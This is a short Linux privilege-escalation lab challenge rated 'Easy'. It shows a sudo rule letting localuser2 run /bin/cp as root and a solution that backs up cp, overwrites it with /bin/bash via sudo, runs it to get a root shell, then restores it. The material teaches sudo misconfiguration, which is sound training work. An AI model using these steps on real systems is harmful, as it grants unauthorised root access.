# Challenge 2:
**Level**: Easy
**Sudo Rule**: `localuser2    ALL=(ALL) NOPASSWD: /bin/cp`

**Notes**: If you can place an arbitrary root owned file anywhere on the system, you can gain access in a myriad of ways. In this case, one can overwrite the cp command with a shell script that runs a shell, and then just run that as root. This sets up several variations on the copying theme.

Solution:
```
sudo -l
cp /bin/cp /tmp
sudo cp -f /bin/bash /bin/cp
sudo cp
id
mv /tmp/cp /bin/cp
```